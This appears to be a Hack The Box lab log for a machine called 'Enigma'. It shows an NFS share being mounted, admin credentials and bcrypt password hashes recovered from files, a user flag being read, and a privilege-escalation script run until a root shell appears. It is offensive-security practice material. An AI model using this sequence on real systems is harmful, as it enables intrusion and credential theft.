  nitblan   ~/HTB/Machines/Enigma  sudo mkdir -p /mnt/enigma
sudo mount -t nfs 10.129.239.191:/srv/nfs/onboarding /mnt/enigma
  nitblan   ~/HTB/Machines/Enigma  mount | grep enigma
ls -la /mnt/enigma
10.129.239.191:/srv/nfs/onboarding on /mnt/enigma type nfs4 (rw,relatime,vers=4.2,rsize=524288,wsize=524288,namlen=255,hard,fatal_neterrors=none,proto=tcp,timeo=600,retrans=2,sec=sys,clientaddr=10.10.15.194,local_lock=none,addr=10.129.239.191)
.rw-r--r--@ 1,8k root 19 feb 13:53  New_Employee_Access.pdf
  nitblan   ~/HTB/Machines/Enigma  showmount -e 10.129.239.19
^C^[[A^C^C^C^C^C^C^C^C^C
  nitblan   ~/HTB/Machines/Enigma 
  nitblan   ~/HTB/Machines/Enigma  showmount -e 10.129.239.191
Export list for 10.129.239.191:
/srv/nfs/onboarding *
  nitblan   ~/HTB/Machines/Enigma  mv /mnt/enigma/New_Employee_Access.pdf .
mv: no se puede borrar '/mnt/enigma/New_Employee_Access.pdf': Sistema de ficheros de sólo lectura
  nitblan   ~/HTB/Machines/Enigma  cp /mnt/enigma/New_Employee_Access.pdf .
  nitblan   ~/HTB/Machines/Enigma  ls
󰡯 Allports  󰡯 Flags   New_Employee_Access.pdf  󰡯 Targeted   Walk.md
  nitblan   ~/HTB/Machines/Enigma 



URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s




INSERT INTO `zz_users` VALUES (1,'admin','$2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu','admin@enigma.htb',1,1,1,'2026-02-18 19:26:52','2026-02-18 19:26:52',NULL,NULL,''),(2,'haris','$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC','haris@enigma.htb',1,5,1,'2026-02-18 20:58:28','2026-05-26 11:07:03',NULL,NULL,'');



haris@enigma:~$ ls
mail  user.txt
haris@enigma:~$ cat user.txt 
49d69a5ac1451a131592eab4e29cf6e5
haris@enigma:~$ 



haris@enigma:/tmp$ python3 privilege.py 
{"logEntry":{"datetimeStarted":"2026-09-25 03:34:01", "actionTitle":"Backup Database", "output":"mysqldump: [Warning] Using a password on the command line interface can be insecure.\nUsage: mysqldump [OPTIONS] database [tables]\nOR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]\nOR     mysqldump [OPTIONS] --all-databases [OPTIONS]\nFor more options, use mysqldump --help\n", "timedOut":false, "exitCode":0, "user":"guest", "userClass":"", "actionIcon":"⛁", "tags":[], "executionTrackingId":"36a70a72-1b35-45f2-a777-740b7b2f12ee", "datetimeFinished":"2026-09-25 03:34:01", "executionStarted":true, "executionFinished":true, "blocked":false, "datetimeIndex":"0", "canKill":false, "datetimeRateLimitExpires":"", "bindingId":"backup_database"}}bash-5.2# ls
bash
chisel_1.12.0_linux_amd64
f
privilege.py
pwn.json
root.sh
snap-private-tmp
systemd-private-3252d7fc313b4358be858806211baf88-dovecot.service-kgG227
systemd-private-3252d7fc313b4358be858806211baf88-fwupd.service-jOq6UT
systemd-private-3252d7fc313b4358be858806211baf88-ModemManager.service-fm6BvL
systemd-private-3252d7fc313b4358be858806211baf88-polkit.service-lUB7MI
systemd-private-3252d7fc313b4358be858806211baf88-systemd-logind.service-16loe3
systemd-private-3252d7fc313b4358be858806211baf88-systemd-resolved.service-wJhdtx
systemd-private-3252d7fc313b4358be858806211baf88-systemd-timesyncd.service-570iiY
systemd-private-3252d7fc313b4358be858806211baf88-upower.service-FFhw3Y
vmware-root_795-4257200573
bash-5.2# whoami
root
bash-5.2# 
